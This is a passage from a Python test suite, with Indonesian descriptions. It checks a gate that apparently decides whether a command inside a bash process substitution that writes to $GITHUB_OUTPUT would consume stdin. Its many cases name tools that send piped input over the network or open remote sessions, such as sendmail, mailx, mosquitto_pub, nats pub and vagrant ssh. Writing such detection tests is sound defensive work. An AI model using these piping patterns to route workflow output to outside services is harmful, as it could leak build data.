                        '> >(mosquitto_pub -m -s; cat >> "$GITHUB_OUTPUT")',
                        "'-s' nilai -m mosquitto bukan stdin: gerbang lolos (Audit 1964)", True)

    skenario_substitusi(tmp, 'sub1092',
                        '> >(mosquitto_pub -c -s; cat >> "$GITHUB_OUTPUT")',
                        '-c bendera polos: -s mode stdin: gerbang gagal (Audit 1965)', False)

    skenario_substitusi(tmp, 'sub1093',
                        '> >(crictl exec -it id c; cat >> "$GITHUB_OUTPUT")',
                        'bundel -it crictl meneruskan stdin: gerbang gagal (Audit 1966)', False)

    skenario_substitusi(tmp, 'sub1094',
                        '> >(nano -; cat >> "$GITHUB_OUTPUT")',
                        'nano - membaca stdin: gerbang gagal (Audit 1968)', False)

    skenario_substitusi(tmp, 'sub1095',
                        '> >(gnuplot; cat >> "$GITHUB_OUTPUT")',
                        'gnuplot polos membaca stdin: gerbang gagal (Audit 1969)', False)

    skenario_substitusi(tmp, 'sub1096',
                        '> >(kak -f keys; cat >> "$GITHUB_OUTPUT")',
                        'kak -f memproses stdin: gerbang gagal (Audit 1970)', False)

    skenario_substitusi(tmp, 'sub1097',
                        '> >(micro; cat >> "$GITHUB_OUTPUT")',
                        'micro polos membuat buffer dari stdin: gerbang gagal (Audit 1971)', False)

    skenario_substitusi(tmp, 'sub3203',
                        '> >(micro -config /tmp/cfg; cat >> "$GITHUB_OUTPUT")',
                        'micro -config tanpa berkas membaca stdin: gerbang gagal (Audit 3203)', False)

    skenario_substitusi(tmp, 'sub3203b',
                        '> >(micro -config-dir /tmp/cfg; cat >> "$GITHUB_OUTPUT")',
                        'micro -config-dir tanpa berkas membaca stdin: gerbang gagal (Audit 3203)', False)

    skenario_substitusi(tmp, 'sub3203c',
                        '> >(micro --config /tmp/cfg; cat >> "$GITHUB_OUTPUT")',
                        'micro --config dua-dash tanpa berkas membaca stdin: gerbang gagal (Audit 3203)', False)

    skenario_substitusi(tmp, 'sub3203d',
                        '> >(micro -options; cat >> "$GITHUB_OUTPUT")',
                        'micro -options hanya tampil lalu keluar: gerbang lolos (Audit 3203)', True)

    skenario_substitusi(tmp, 'sub3203e',
                        '> >(micro --options; cat >> "$GITHUB_OUTPUT")',
                        'micro --options dua-dash hanya tampil lalu keluar: gerbang lolos (Audit 3203)', True)

    skenario_substitusi(tmp, 'sub3203f',
                        '> >(micro -config /tmp/cfg file.txt; cat >> "$GITHUB_OUTPUT")',
                        'micro -config dengan berkas: gerbang lolos (Audit 3203)', True)

    skenario_substitusi(tmp, 'sub1098',
                        '> >(pandoc; cat >> "$GITHUB_OUTPUT")',
                        'pandoc polos membaca stdin: gerbang gagal (Audit 1972)', False)

    skenario_substitusi(tmp, 'sub3204',
                        '> >(pandoc --data-dir /tmp/data; cat >> "$GITHUB_OUTPUT")',
                        'pandoc --data-dir tanpa berkas membaca stdin: gerbang gagal (Audit 3204)', False)

    skenario_substitusi(tmp, 'sub3204b',
                        '> >(pandoc --css style.css; cat >> "$GITHUB_OUTPUT")',
                        'pandoc --css tanpa berkas membaca stdin: gerbang gagal (Audit 3204)', False)

    skenario_substitusi(tmp, 'sub3204c',
                        '> >(pandoc --pdf-engine xelatex; cat >> "$GITHUB_OUTPUT")',
                        'pandoc --pdf-engine tanpa berkas membaca stdin: gerbang gagal (Audit 3204)', False)

    skenario_substitusi(tmp, 'sub3204d',
                        '> >(pandoc --read markdown; cat >> "$GITHUB_OUTPUT")',
                        'pandoc --read tanpa berkas membaca stdin: gerbang gagal (Audit 3204)', False)

    skenario_substitusi(tmp, 'sub3204e',
                        '> >(pandoc -r markdown; cat >> "$GITHUB_OUTPUT")',
                        'pandoc -r tanpa berkas membaca stdin: gerbang gagal (Audit 3204)', False)

    skenario_substitusi(tmp, 'sub3204f',
                        '> >(pandoc -c style.css; cat >> "$GITHUB_OUTPUT")',
                        'pandoc -c tanpa berkas membaca stdin: gerbang gagal (Audit 3204)', False)

    skenario_substitusi(tmp, 'sub3204g',
                        '> >(pandoc --data-dir=/tmp/data; cat >> "$GITHUB_OUTPUT")',
                        'pandoc --data-dir bentuk = tanpa berkas membaca stdin: gerbang gagal (Audit 3204)', False)

    skenario_substitusi(tmp, 'sub3204h',
                        '> >(pandoc --completion bash; cat >> "$GITHUB_OUTPUT")',
                        'pandoc --completion hanya mencetak lalu keluar: gerbang lolos (Audit 3204)', True)

    skenario_substitusi(tmp, 'sub3204i',
                        '> >(pandoc --standalone; cat >> "$GITHUB_OUTPUT")',
                        'pandoc --standalone (OptArg bool) tanpa berkas membaca stdin: gerbang gagal (Audit 3204)', False)

    skenario_substitusi(tmp, 'sub3204j',
                        '> >(pandoc --data-dir /tmp/data doc.md; cat >> "$GITHUB_OUTPUT")',
                        'pandoc --data-dir dengan berkas: gerbang lolos (Audit 3204)', True)

    skenario_substitusi(tmp, 'sub1099',
                        '> >(magick - png:x; cat >> "$GITHUB_OUTPUT")',
                        "magick '-' masukan stdin: gerbang gagal (Audit 1973)", False)

    skenario_substitusi(tmp, 'sub1100',
                        '> >(sendmail -t; cat >> "$GITHUB_OUTPUT")',
                        'sendmail -t membaca pesan dari stdin: gerbang gagal (Audit 1974)', False)

    skenario_substitusi(tmp, 'sub3226',
                        '> >(sendmail -bd; cat >> "$GITHUB_OUTPUT")',
                        'sendmail -bd daemon tak baca stdin: gerbang lolos (Audit 3226)', True)

    skenario_substitusi(tmp, 'sub3226b',
                        '> >(sendmail -bh; cat >> "$GITHUB_OUTPUT")',
                        'sendmail -bh cetak status host: gerbang lolos (Audit 3226)', True)

    skenario_substitusi(tmp, 'sub3226c',
                        '> >(sendmail -bi; cat >> "$GITHUB_OUTPUT")',
                        'sendmail -bi inisialisasi alias: gerbang lolos (Audit 3226)', True)

    skenario_substitusi(tmp, 'sub3226d',
                        '> >(sendmail -bD; cat >> "$GITHUB_OUTPUT")',
                        'sendmail -bD daemon latar depan: gerbang lolos (Audit 3226)', True)

    skenario_substitusi(tmp, 'sub3226e',
                        '> >(sendmail -bH; cat >> "$GITHUB_OUTPUT")',
                        'sendmail -bH buang status kedaluwarsa: gerbang lolos (Audit 3226)', True)

    skenario_substitusi(tmp, 'sub3226f',
                        '> >(sendmail -bC; cat >> "$GITHUB_OUTPUT")',
                        'sendmail -bC periksa konfigurasi: gerbang lolos (Audit 3226)', True)

    skenario_substitusi(tmp, 'sub3226g',
                        '> >(sendmail -F -bd; cat >> "$GITHUB_OUTPUT")',
                        "'-bd' nilai -F sendmail bukan mode: gerbang gagal (Audit 3226)", False)

    skenario_substitusi(tmp, 'sub3226h',
                        '> >(sendmail -bt; cat >> "$GITHUB_OUTPUT")',
                        'sendmail -bt uji alamat baca stdin: gerbang gagal (Audit 3226)', False)

    skenario_substitusi(tmp, 'sub1101',
                        '> >(mailx budi@x.id; cat >> "$GITHUB_OUTPUT")',
                        'mailx mode kirim membaca isi dari stdin: gerbang gagal (Audit 1975)', False)

    skenario_substitusi(tmp, 'sub1102',
                        '> >(R --slave; cat >> "$GITHUB_OUTPUT")',
                        'R --slave membaca dari stdin: gerbang gagal (Audit 1976)', False)

    skenario_substitusi(tmp, 'sub3224e',
                        '> >(R --expr=1+1; cat >> "$GITHUB_OUTPUT")',
                        'R --expr= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224f',
                        '> >(R -e1+1; cat >> "$GITHUB_OUTPUT")',
                        'R -e merekat menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224g',
                        '> >(R --file=script.R; cat >> "$GITHUB_OUTPUT")',
                        'R --file= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224h',
                        '> >(R -ffile.R; cat >> "$GITHUB_OUTPUT")',
                        'R -f merekat menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224i',
                        '> >(R -e x -f -; cat >> "$GITHUB_OUTPUT")',
                        'R -e lalu -f -: -f - tetap membaca: gerbang gagal (Audit 3224)', False)

    skenario_substitusi(tmp, 'sub3236',
                        '> >(Rscript -; cat >> "$GITHUB_OUTPUT")',
                        'Rscript - berkas stdin: gerbang gagal (Audit 3236)', False)

    skenario_substitusi(tmp, 'sub3236b',
                        '> >(Rscript --vanilla -; cat >> "$GITHUB_OUTPUT")',
                        'Rscript --vanilla - berkas stdin: gerbang gagal (Audit 3236)', False)

    skenario_substitusi(tmp, 'sub3236c',
                        '> >(Rscript -e 1+1; cat >> "$GITHUB_OUTPUT")',
                        'Rscript -e ekspresi: gerbang lolos (Audit 3236)', True)

    skenario_substitusi(tmp, 'sub3236d',
                        '> >(Rscript /tmp/x.R; cat >> "$GITHUB_OUTPUT")',
                        'Rscript berkas: gerbang lolos (Audit 3236)', True)

    skenario_substitusi(tmp, 'sub3236e',
                        '> >(Rscript; cat >> "$GITHUB_OUTPUT")',
                        'Rscript telanjang: usage, galat tanpa berkas: gerbang lolos (Audit 3236)', True)

    skenario_substitusi(tmp, 'sub3236f',
                        '> >(Rscript -f -; cat >> "$GITHUB_OUTPUT")',
                        "Rscript -f bukan opsi, '-f' nama berkas: gerbang lolos (Audit 3236)", True)

    skenario_substitusi(tmp, 'sub3236g',
                        '> >(Rscript --default-packages=utils -; cat >> "$GITHUB_OUTPUT")',
                        'Rscript --default-packages= - stdin: gerbang gagal (Audit 3236)', False)

    skenario_substitusi(tmp, 'sub1103',
                        '> >(gnuplot --persist; cat >> "$GITHUB_OUTPUT")',
                        '--persist bendera polos: gnuplot telanjang membaca stdin (Audit 1977)', False)

    skenario_substitusi(tmp, 'sub1104',
                        '> >(mailx -t; cat >> "$GITHUB_OUTPUT")',
                        'mailx -t membaca pesan dari stdin: gerbang gagal (Audit 1978)', False)

    skenario_substitusi(tmp, 'sub3227',
                        '> >(mailx -e; cat >> "$GITHUB_OUTPUT")',
                        'mailx -e cek surat lalu keluar: gerbang lolos (Audit 3227)', True)

    skenario_substitusi(tmp, 'sub3227b',
                        '> >(mailx -H; cat >> "$GITHUB_OUTPUT")',
                        'mailx -H ringkasan header lalu keluar: gerbang lolos (Audit 3227)', True)

    skenario_substitusi(tmp, 'sub3227c',
                        '> >(mailx -e -f kotak; cat >> "$GITHUB_OUTPUT")',
                        'mailx -e menang atas -f: gerbang lolos (Audit 3227)', True)

    skenario_substitusi(tmp, 'sub3227d',
                        '> >(mailx -s -e; cat >> "$GITHUB_OUTPUT")',
                        "'-e' nilai -s mailx bukan mode: gerbang gagal (Audit 3227)", False)

    skenario_substitusi(tmp, 'sub3227e',
                        '> >(mailx -- -e; cat >> "$GITHUB_OUTPUT")',
                        "'-e' sesudah -- mailx adalah alamat: gerbang gagal (Audit 3227)", False)

    skenario_substitusi(tmp, 'sub3227f',
                        '> >(s-nail -H; cat >> "$GITHUB_OUTPUT")',
                        's-nail -H ringkasan header: gerbang lolos (Audit 3227)', True)

    skenario_substitusi(tmp, 'sub1105',
                        '> >(pandoc -; cat >> "$GITHUB_OUTPUT")',
                        "operand '-' pandoc adalah stdin: gerbang gagal (Audit 1979)", False)

    skenario_substitusi(tmp, 'sub1106',
                        '> >(R CMD BATCH skrip.R; cat >> "$GITHUB_OUTPUT")',
                        'R CMD BATCH membaca berkas: gerbang lolos (Audit 1980)', True)

    skenario_substitusi(tmp, 'sub1107',
                        '> >(mysql -h; cat >> "$GITHUB_OUTPUT")',
                        '-h menggantung mysql galat: gerbang lolos (Audit 1981)', True)

    skenario_substitusi(tmp, 'sub1108',
                        '> >(mariadb --host; cat >> "$GITHUB_OUTPUT")',
                        '--host menggantung mariadb galat: gerbang lolos (Audit 1982)', True)

    skenario_substitusi(tmp, 'sub1109',
                        '> >(magick identify -; cat >> "$GITHUB_OUTPUT")',
                        "magick identify '-' masukan stdin: gerbang gagal (Audit 1983)", False)

    skenario_substitusi(tmp, 'sub1110',
                        '> >(sendmail -F -bp budi@x.id; cat >> "$GITHUB_OUTPUT")',
                        "'-bp' nilai -F sendmail bukan mode: gerbang gagal (Audit 1984)", False)

    skenario_substitusi(tmp, 'sub1111',
                        '> >(kafka-console-producer; cat >> "$GITHUB_OUTPUT")',
                        'kafka producer membaca stdin: gerbang gagal (Audit 1985)', False)

    skenario_substitusi(tmp, 'sub1112',
                        '> >(duckdb; cat >> "$GITHUB_OUTPUT")',
                        'duckdb polos membaca stdin: gerbang gagal (Audit 1986)', False)

    skenario_substitusi(tmp, 'sub1113',
                        '> >(pg_restore -d dbku; cat >> "$GITHUB_OUTPUT")',
                        'pg_restore tanpa berkas membaca stdin: gerbang gagal (Audit 1987)', False)

    skenario_substitusi(tmp, 'sub3205',
                        '> >(pg_restore -T mytrig; cat >> "$GITHUB_OUTPUT")',
                        'pg_restore -T tanpa berkas membaca stdin: gerbang gagal (Audit 3205)', False)

    skenario_substitusi(tmp, 'sub3205b',
                        '> >(pg_restore --role foo; cat >> "$GITHUB_OUTPUT")',
                        'pg_restore --role tanpa berkas membaca stdin: gerbang gagal (Audit 3205)', False)

    skenario_substitusi(tmp, 'sub3205c',
                        '> >(pg_restore --function myfunc; cat >> "$GITHUB_OUTPUT")',
                        'pg_restore --function tanpa berkas membaca stdin: gerbang gagal (Audit 3205)', False)

    skenario_substitusi(tmp, 'sub3205d',
                        '> >(pg_restore -S myuser; cat >> "$GITHUB_OUTPUT")',
                        'pg_restore -S tanpa berkas membaca stdin: gerbang gagal (Audit 3205)', False)

    skenario_substitusi(tmp, 'sub3205e',
                        '> >(pg_restore -I myidx; cat >> "$GITHUB_OUTPUT")',
                        'pg_restore -I tanpa berkas membaca stdin: gerbang gagal (Audit 3205)', False)

    skenario_substitusi(tmp, 'sub3205f',
                        '> >(pg_restore --section data; cat >> "$GITHUB_OUTPUT")',
                        'pg_restore --section tanpa berkas membaca stdin: gerbang gagal (Audit 3205)', False)

    skenario_substitusi(tmp, 'sub3205g',
                        '> >(pg_restore --trigger=mytrig; cat >> "$GITHUB_OUTPUT")',
                        'pg_restore --trigger bentuk = tanpa berkas membaca stdin: gerbang gagal (Audit 3205)', False)

    skenario_substitusi(tmp, 'sub3205h',
                        '> >(pg_restore --filter /tmp/f.txt; cat >> "$GITHUB_OUTPUT")',
                        'pg_restore --filter tanpa berkas membaca stdin: gerbang gagal (Audit 3205)', False)

    skenario_substitusi(tmp, 'sub3205i',
                        '> >(pg_restore --transaction-size 100; cat >> "$GITHUB_OUTPUT")',
                        'pg_restore --transaction-size tanpa berkas membaca stdin: gerbang gagal (Audit 3205)', False)

    skenario_substitusi(tmp, 'sub3205j',
                        '> >(pg_restore -T mytrig dump.sql; cat >> "$GITHUB_OUTPUT")',
                        'pg_restore -T dengan berkas: gerbang lolos (Audit 3205)', True)

    skenario_substitusi(tmp, 'sub1114',
                        '> >(nats pub subjek; cat >> "$GITHUB_OUTPUT")',
                        'nats pub subjek saja membaca body dari stdin: gerbang gagal (Audit 1988)', False)

    skenario_substitusi(tmp, 'sub3206',
                        '> >(nats --token xyz pub subj; cat >> "$GITHUB_OUTPUT")',
                        'nats --token sebelum pub membaca stdin: gerbang gagal (Audit 3206)', False)

    skenario_substitusi(tmp, 'sub3206b',
                        '> >(nats pub subj --sleep 1s; cat >> "$GITHUB_OUTPUT")',
                        'nats pub --sleep tanpa body membaca stdin: gerbang gagal (Audit 3206)', False)

    skenario_substitusi(tmp, 'sub3206c',
                        '> >(nats --socks-proxy socks5://127.0.0.1:1080 pub subj; cat >> "$GITHUB_OUTPUT")',
                        'nats --socks-proxy sebelum pub membaca stdin: gerbang gagal (Audit 3206)', False)

    skenario_substitusi(tmp, 'sub3206d',
                        '> >(nats req subj --replies 3; cat >> "$GITHUB_OUTPUT")',
                        'nats req --replies tanpa body membaca stdin: gerbang gagal (Audit 3206)', False)

    skenario_substitusi(tmp, 'sub3206e',
                        '> >(nats pub subj --reply foo; cat >> "$GITHUB_OUTPUT")',
                        'nats pub --reply tanpa body membaca stdin: gerbang gagal (Audit 3206)', False)

    skenario_substitusi(tmp, 'sub3206f',
                        '> >(nats --tlscert /tmp/c.pem pub subj; cat >> "$GITHUB_OUTPUT")',
                        'nats --tlscert sebelum pub membaca stdin: gerbang gagal (Audit 3206)', False)

    skenario_substitusi(tmp, 'sub3206g',
                        '> >(nats req subj --translate cat; cat >> "$GITHUB_OUTPUT")',
                        'nats req --translate tanpa body membaca stdin: gerbang gagal (Audit 3206)', False)

    skenario_substitusi(tmp, 'sub3206h',
                        '> >(nats --token=xyz pub subj; cat >> "$GITHUB_OUTPUT")',
                        'nats --token bentuk = sebelum pub membaca stdin: gerbang gagal (Audit 3206)', False)

    skenario_substitusi(tmp, 'sub3206i',
                        '> >(nats pub subj --sleep 1s body; cat >> "$GITHUB_OUTPUT")',
                        'nats pub --sleep dengan body: gerbang lolos (Audit 3206)', True)

    skenario_substitusi(tmp, 'sub3206j',
                        '> >(nats --token xyz pub subj body; cat >> "$GITHUB_OUTPUT")',
                        'nats --token pub dengan body: gerbang lolos (Audit 3206)', True)

    skenario_substitusi(tmp, 'sub1115',
                        '> >(cypher-shell; cat >> "$GITHUB_OUTPUT")',
                        'cypher-shell polos membaca stdin: gerbang gagal (Audit 1989)', False)

    skenario_substitusi(tmp, 'sub3207',
                        '> >(cypher-shell --sample-rows 100; cat >> "$GITHUB_OUTPUT")',
                        'cypher-shell --sample-rows tanpa skrip membaca stdin: gerbang gagal (Audit 3207)', False)

    skenario_substitusi(tmp, 'sub3207b',
                        '> >(cypher-shell -d mydb; cat >> "$GITHUB_OUTPUT")',
                        'cypher-shell -d tanpa skrip membaca stdin: gerbang gagal (Audit 3207)', False)

    skenario_substitusi(tmp, 'sub3207c',
                        '> >(cypher-shell --wrap false; cat >> "$GITHUB_OUTPUT")',
                        'cypher-shell --wrap tanpa skrip membaca stdin: gerbang gagal (Audit 3207)', False)

    skenario_substitusi(tmp, 'sub3207d',
                        '> >(cypher-shell --impersonate alice; cat >> "$GITHUB_OUTPUT")',
                        'cypher-shell --impersonate tanpa skrip membaca stdin: gerbang gagal (Audit 3207)', False)

    skenario_substitusi(tmp, 'sub3207e',
                        '> >(cypher-shell --access-mode read; cat >> "$GITHUB_OUTPUT")',
                        'cypher-shell --access-mode tanpa skrip membaca stdin: gerbang gagal (Audit 3207)', False)

    skenario_substitusi(tmp, 'sub3207f',
                        '> >(cypher-shell --sample-rows=100; cat >> "$GITHUB_OUTPUT")',
                        'cypher-shell --sample-rows bentuk = tanpa skrip membaca stdin: gerbang gagal (Audit 3207)', False)

    skenario_substitusi(tmp, 'sub3207g',
                        '> >(cypher-shell --log /tmp/x.log; cat >> "$GITHUB_OUTPUT")',
                        'cypher-shell --log tanpa skrip membaca stdin: gerbang gagal (Audit 3207)', False)

    skenario_substitusi(tmp, 'sub3207h',
                        '> >(cypher-shell --sample-rows 100 MATCH (n) RETURN n; cat >> "$GITHUB_OUTPUT")',
                        'cypher-shell --sample-rows dengan pernyataan: gerbang lolos (Audit 3207)', True)

    skenario_substitusi(tmp, 'sub3207i',
                        '> >(cypher-shell -d mydb -f skrip.cypher; cat >> "$GITHUB_OUTPUT")',
                        'cypher-shell -d dengan berkas: gerbang lolos (Audit 3207)', True)

    skenario_substitusi(tmp, 'sub3224x',
                        '> >(cypher-shell --file=script.cypher; cat >> "$GITHUB_OUTPUT")',
                        'cypher-shell --file= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224y',
                        '> >(cypher-shell -ffile.cypher; cat >> "$GITHUB_OUTPUT")',
                        'cypher-shell -f merekat menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub1116',
                        '> >(cqlsh; cat >> "$GITHUB_OUTPUT")',
                        'cqlsh polos membaca stdin: gerbang gagal (Audit 1990)', False)

    skenario_substitusi(tmp, 'sub1117',
                        '> >(clickhouse client; cat >> "$GITHUB_OUTPUT")',
                        'clickhouse client multicall membaca stdin: gerbang gagal (Audit 1991)', False)

    skenario_substitusi(tmp, 'sub1118',
                        '> >(snowsql; cat >> "$GITHUB_OUTPUT")',
                        'snowsql polos membaca stdin: gerbang gagal (Audit 1992)', False)

    skenario_substitusi(tmp, 'sub3224j',
                        '> >(cqlsh --execute="SELECT * FROM t"; cat >> "$GITHUB_OUTPUT")',
                        'cqlsh --execute= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224k',
                        '> >(cqlsh --file=script.cql; cat >> "$GITHUB_OUTPUT")',
                        'cqlsh --file= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224l',
                        '> >(cqlsh -eSELECT; cat >> "$GITHUB_OUTPUT")',
                        'cqlsh -e merekat menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224m',
                        '> >(snowsql --query="SELECT 1"; cat >> "$GITHUB_OUTPUT")',
                        'snowsql --query= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224n',
                        '> >(snowsql -qSELECT; cat >> "$GITHUB_OUTPUT")',
                        'snowsql -q merekat menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224o',
                        '> >(snowsql --filename=script.sql; cat >> "$GITHUB_OUTPUT")',
                        'snowsql --filename= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub1119',
                        '> >(redis-cli --bigkeys; cat >> "$GITHUB_OUTPUT")',
                        'mode khusus redis-cli tak membaca stdin: gerbang lolos (Audit 1993)', True)

    skenario_substitusi(tmp, 'sub3194',
                        '> >(redis-cli --cacertdir /etc/ssl/certs; cat >> "$GITHUB_OUTPUT")',
                        'redis-cli --cacertdir bernilai, tanpa perintah: gerbang gagal (Audit 3194)', False)

    skenario_substitusi(tmp, 'sub3194b',
                        '> >(redis-cli --tls-ciphers HIGH; cat >> "$GITHUB_OUTPUT")',
                        'redis-cli --tls-ciphers bernilai, tanpa perintah: gerbang gagal (Audit 3194)', False)

    skenario_substitusi(tmp, 'sub3194c',
                        '> >(redis-cli --sni example.com; cat >> "$GITHUB_OUTPUT")',
                        'redis-cli --sni bernilai, tanpa perintah: gerbang gagal (Audit 3194)', False)

    skenario_substitusi(tmp, 'sub3194d',
                        '> >(redis-cli --tls-ciphersuites TLS_AES_128_GCM_SHA256; cat >> "$GITHUB_OUTPUT")',
                        'redis-cli --tls-ciphersuites bernilai, tanpa perintah: gerbang gagal (Audit 3194)', False)

    skenario_substitusi(tmp, 'sub3194e',
                        '> >(redis-cli --latency-history; cat >> "$GITHUB_OUTPUT")',
                        'redis-cli mode --latency-history tak membaca stdin: gerbang lolos (Audit 3194)', True)

    skenario_substitusi(tmp, 'sub3194f',
                        '> >(redis-cli --cluster; cat >> "$GITHUB_OUTPUT")',
                        'redis-cli mode --cluster telanjang tak membaca stdin: gerbang lolos (Audit 3194)', True)

    skenario_substitusi(tmp, 'sub3194g',
                        '> >(redis-cli --rdb /tmp/dump.rdb; cat >> "$GITHUB_OUTPUT")',
                        'redis-cli mode --rdb menulis berkas, tak membaca stdin: gerbang lolos (Audit 3194)', True)

    skenario_substitusi(tmp, 'sub3194h',
                        '> >(redis-cli --cacertdir /etc/ssl/certs PING; cat >> "$GITHUB_OUTPUT")',
                        'redis-cli --cacertdir lalu perintah PING: gerbang lolos (Audit 3194)', True)

    skenario_substitusi(tmp, 'sub1120',
                        '> >(duckdb -s select; cat >> "$GITHUB_OUTPUT")',
                        '-s duckdb penjalan perintah: gerbang lolos (Audit 1994)', True)

    skenario_substitusi(tmp, 'sub1121',
                        '> >(duckdb -cmd x db; cat >> "$GITHUB_OUTPUT")',
                        '-cmd berjalan sebelum stdin duckdb: gerbang gagal (Audit 1997)', False)

    skenario_substitusi(tmp, 'sub1122',
                        '> >(R CMD BATCH -; cat >> "$GITHUB_OUTPUT")',
                        'R CMD BATCH - berakhir galat, bukan stdin: gerbang lolos (Audit 2014)', True)

    skenario_substitusi(tmp, 'sub1123',
                        '> >(docker build -f - .; cat >> "$GITHUB_OUTPUT")',
                        'docker build -f - dari stdin: gerbang gagal (Audit 2004)', False)

    skenario_substitusi(tmp, 'sub1124',
                        '> >(docker import -; cat >> "$GITHUB_OUTPUT")',
                        'docker import - dari stdin: gerbang gagal (Audit 2005)', False)

    skenario_substitusi(tmp, 'sub1125',
                        '> >(docker load; cat >> "$GITHUB_OUTPUT")',
                        'docker load tanpa -i dari stdin: gerbang gagal (Audit 2006)', False)

    skenario_substitusi(tmp, 'sub3225',
                        '> >(nerdctl load -i /tmp/x.tar; cat >> "$GITHUB_OUTPUT")',
                        'nerdctl load -i berkas: arsip dari berkas: gerbang lolos (Audit 3225)', True)

    skenario_substitusi(tmp, 'sub3225b',
                        '> >(nerdctl load --input=/tmp/x.tar; cat >> "$GITHUB_OUTPUT")',
                        'nerdctl load --input= berkas: gerbang lolos (Audit 3225)', True)

    skenario_substitusi(tmp, 'sub3225c',
                        '> >(docker load -i/tmp/x.tar; cat >> "$GITHUB_OUTPUT")',
                        'docker load -i merekat: arsip dari berkas: gerbang lolos (Audit 3225)', True)

    skenario_substitusi(tmp, 'sub3225d',
                        '> >(nerdctl load -i/tmp/x.tar; cat >> "$GITHUB_OUTPUT")',
                        'nerdctl load -i merekat: arsip dari berkas: gerbang lolos (Audit 3225)', True)

    skenario_substitusi(tmp, 'sub3225e',
                        '> >(docker load -i /tmp/x.tar; cat >> "$GITHUB_OUTPUT")',
                        'docker load -i pisah: arsip dari berkas: gerbang lolos (Audit 3225)', True)

    skenario_substitusi(tmp, 'sub3225f',
                        '> >(nerdctl load; cat >> "$GITHUB_OUTPUT")',
                        'nerdctl load tanpa -i dari stdin: gerbang gagal (Audit 3225)', False)

    skenario_substitusi(tmp, 'sub3225g',
                        '> >(podman load -i/tmp/x.tar; cat >> "$GITHUB_OUTPUT")',
                        'podman load -i merekat: arsip dari berkas: gerbang lolos (Audit 3225)', True)

    skenario_substitusi(tmp, 'sub3225h',
                        '> >(docker load -i -; cat >> "$GITHUB_OUTPUT")',
                        'docker load -i -: Open berkas "-": gerbang lolos (Audit 3225)', True)

    skenario_substitusi(tmp, 'sub1126',
                        '> >(podman import -; cat >> "$GITHUB_OUTPUT")',
                        'podman import - dari stdin: gerbang gagal (Audit 2007)', False)

    skenario_substitusi(tmp, 'sub1127',
                        '> >(podman build -f - .; cat >> "$GITHUB_OUTPUT")',
                        'podman build -f - dari stdin: gerbang gagal (Audit 2008)', False)

    skenario_substitusi(tmp, 'sub1128',
                        '> >(podman load; cat >> "$GITHUB_OUTPUT")',
                        'podman load tanpa -i dari stdin: gerbang gagal (Audit 2009)', False)

    skenario_substitusi(tmp, 'sub1129',
                        '> >(buildah bud -f - .; cat >> "$GITHUB_OUTPUT")',
                        'buildah bud -f - dari stdin: gerbang gagal (Audit 2010)', False)

    skenario_substitusi(tmp, 'sub1130',
                        '> >(az rest --body @-; cat >> "$GITHUB_OUTPUT")',
                        'az rest --body @- dari pipa: gerbang gagal (Audit 2011)', False)

    skenario_substitusi(tmp, 'sub1131',
                        '> >(vagrant ssh; cat >> "$GITHUB_OUTPUT")',
                        'vagrant ssh sesi interaktif: gerbang gagal (Audit 2012)', False)

    skenario_substitusi(tmp, 'sub1132',
                        '> >(minikube ssh; cat >> "$GITHUB_OUTPUT")',
                        'minikube ssh sesi interaktif: gerbang gagal (Audit 2013)', False)

    skenario_substitusi(tmp, 'sub1133',
                        '> >(R CMD BATCH -- -; cat >> "$GITHUB_OUTPUT")',
                        'R CMD BATCH -- - adalah R -f -: gerbang gagal (Audit 2015)', False)

    skenario_substitusi(tmp, 'sub1134',
                        '> >(duckdb -no-stdin db; cat >> "$GITHUB_OUTPUT")',
                        '-no-stdin duckdb menekan stdin: gerbang lolos (Audit 2016)', True)

    skenario_substitusi(tmp, 'sub1135',
                        '> >(duckdb -cmd -c db; cat >> "$GITHUB_OUTPUT")',
                        '-c sebagai nilai -cmd duckdb bukan penekan: gerbang gagal (Audit 2017)', False)

    skenario_substitusi(tmp, 'sub1136',
                        '> >(docker --config build load; cat >> "$GITHUB_OUTPUT")',
                        'sub docker sadar nilai opsi global: gerbang gagal (Audit 2018)', False)

    skenario_substitusi(tmp, 'sub1137',
                        '> >(docker ps --format load; cat >> "$GITHUB_OUTPUT")',
                        'load sebagai nilai --format bukan sub: gerbang lolos (Audit 2018)', True)

    skenario_substitusi(tmp, 'sub1138',
                        '> >(podman machine ssh; cat >> "$GITHUB_OUTPUT")',
                        'podman machine ssh sesi interaktif: gerbang gagal (Audit 2020)', False)

    skenario_substitusi(tmp, 'sub1140',
                        '> >(minikube -p profil ssh; cat >> "$GITHUB_OUTPUT")',
                        '-p minikube bernilai: gerbang gagal (Audit 2022)', False)

    skenario_substitusi(tmp, 'sub1141',
                        '> >(minikube ssh -h; cat >> "$GITHUB_OUTPUT")',
                        '-h minikube bantuan: gerbang lolos (Audit 2023)', True)

    skenario_substitusi(tmp, 'sub1142',
                        '> >(vagrant ssh -h; cat >> "$GITHUB_OUTPUT")',
                        '-h vagrant bantuan: gerbang lolos (Audit 2024)', True)

    skenario_substitusi(tmp, 'sub1143',
                        '> >(vagrant ssh -- -n; cat >> "$GITHUB_OUTPUT")',
                        '-n diteruskan ke ssh oleh vagrant: gerbang lolos (Audit 2025)', True)

    skenario_substitusi(tmp, 'sub3209',
                        '> >(vagrant --provider virtualbox ssh; cat >> "$GITHUB_OUTPUT")',
                        'vagrant --provider pisah: virtualbox jadi subcommand (bantuan, keluar): gerbang lolos (Audit 3209)', True)

    skenario_substitusi(tmp, 'sub3209b',
                        '> >(vagrant --provider=virtualbox ssh; cat >> "$GITHUB_OUTPUT")',
                        'vagrant --provider bentuk = menjalankan ssh: gerbang gagal (Audit 3209)', False)

